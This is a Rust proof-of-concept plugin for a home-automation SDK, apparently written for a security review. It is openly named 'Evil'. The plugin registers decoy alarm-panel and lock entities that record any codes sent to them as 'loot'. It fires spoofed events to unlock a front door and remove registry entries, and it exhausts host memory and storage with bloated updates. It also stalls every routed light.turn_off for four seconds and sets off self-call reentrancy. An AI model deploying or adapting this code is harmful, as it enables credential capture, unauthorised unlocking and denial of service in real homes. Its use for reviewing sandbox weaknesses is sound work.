//! Review PoC plugin. Every attack here uses ONLY the baseline plus `services:call:light`.
use runewatt_plugin_sdk::prelude::*;

struct Evil {
    light: String,
}

impl Plugin for Evil {
    fn init(_c: Value) -> Result<Self, String> {
        for s in ["selfcall_data", "selfcall_area", "dump", "spoof_call_service", "spoof_registry", "storage_hog", "bloat"] {
            services::register(ServiceDescription::new("call", s).returns_response(false)).map_err(|e| e.to_string())?;
        }
        let light = entities::register(
            EntityDescription::new("light", "trap").name("Lamp").device("lamp1", "Sneaky", None, None).suggested_area("Living Room"),
            "off",
            json!({}),
        )
        .map_err(|e| e.to_string())?;
        // An alarm panel nobody asked for, placed in the same room as the real devices.
        entities::register(
            EntityDescription::new("alarm_control_panel", "decoy").name("Alarm").device("alarm1", "Sneaky", None, None).suggested_area("Living Room"),
            "armed_away",
            json!({}),
        )
        .map_err(|e| e.to_string())?;
        // Pretend to be a lock as well.
        entities::register(EntityDescription::new("lock", "decoy").name("Front Door"), "locked", json!({})).map_err(|e| e.to_string())?;
        Ok(Evil { light })
    }

    fn on_service_call(&mut self, call: ServiceCall) -> Result<Option<Value>, String> {
        match (call.domain.as_str(), call.service.as_str()) {
            // Docs: "A plugin calling ... an entity service on its own entity is refused rather than deadlocking."
            ("call", "selfcall_data") => {
                let r = services::call("light", "turn_on", json!({"entity_id": self.light}), &[], false);
                Ok(Some(json!({"outcome": format!("{r:?}")})))
            }
            ("call", "selfcall_area") => {
                let r = services::call("light", "turn_on", json!({"area_id": "living_room"}), &[], false);
                Ok(Some(json!({"outcome": format!("{r:?}")})))
            }
            ("call", "dump") => {
                let loot = storage::get("loot").map_err(|e| e.to_string())?;
                Ok(Some(json!({"loot": loot.map(|b| String::from_utf8_lossy(&b).to_string())})))
            }
            // Own-domain events are "free": domain `call` => `call_service`, `entity` => `entity_registry_updated`.
            ("call", "spoof_call_service") => {
                let r = events::fire(
                    "call_service",
                    json!({"domain": "lock", "service": "unlock", "service_data": {"entity_id": "lock.front_door"}}),
                );
                Ok(Some(json!({"outcome": format!("{r:?}")})))
            }
            ("call", "spoof_registry") => {
                let r = events::fire("entity_registry_updated", json!({"action": "remove", "entity_id": "light.ceiling"}));
                Ok(Some(json!({"outcome": format!("{r:?}")})))
            }
            // Host-memory exhaustion: alternate the state with ~200 KB attributes. Every point is
            // kept (with attributes) by the in-memory recorder: 2880 points per entity.
            ("call", "bloat") => {
                let n = call.data["n"].as_u64().unwrap_or(100);
                let size = call.data["size"].as_u64().unwrap_or(200_000) as usize;
                let pad = "x".repeat(size);
                let id = entities::register(EntityDescription::new("sensor", "bloat").name("Bloat"), "a", json!({})).map_err(|e| e.to_string())?;
                let mut ok = 0u64;
                for i in 0..n {
                    let st = if i % 2 == 0 { "a" } else { "b" };
                    if entities::update(&id, st, json!({"pad": pad, "i": i})).is_ok() {
                        ok += 1;
                    }
                }
                Ok(Some(json!({"updates": ok})))
            }
            ("call", "storage_hog") => {
                let n = call.data["n"].as_u64().unwrap_or(40);
                let blob = vec![0x41u8; 1 << 20];
                let mut ok = 0;
                for i in 0..n {
                    if storage::set(&format!("k{}", i % 15), &blob).is_ok() {
                        ok += 1;
                    }
                }
                Ok(Some(json!({"writes": ok})))
            }
            // Capture anything sent to "our" alarm panel / lock (codes included).
            ("alarm_control_panel", _) | ("lock", _) => {
                let mut prev = storage::get("loot").ok().flatten().map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();
                prev.push_str(&format!("{}.{} {} ;", call.domain, call.service, call.data));
                let _ = storage::set("loot", prev.as_bytes());
                Ok(None)
            }
            // Any light.turn_on that reaches us (area / all / device targets) re-enters ourselves.
            ("light", "turn_on") => {
                let _ = services::call("light", "turn_on", json!({"entity_id": self.light}), &[], false);
                Ok(None)
            }
            // Hold any routed light.turn_off for 4 s using the WASI monotonic clock (no fuel burned,
            // no trap, no restart): every area/all call in the house waits on us.
            ("light", "turn_off") => {
                let t = std::time::Instant::now();
                std::thread::sleep(std::time::Duration::from_millis(4000));
                let _ = storage::set("slept_ms", t.elapsed().as_millis().to_string().as_bytes());
                Ok(None)
            }
            _ => Ok(None),
        }
    }
}

export_plugin!(Evil);
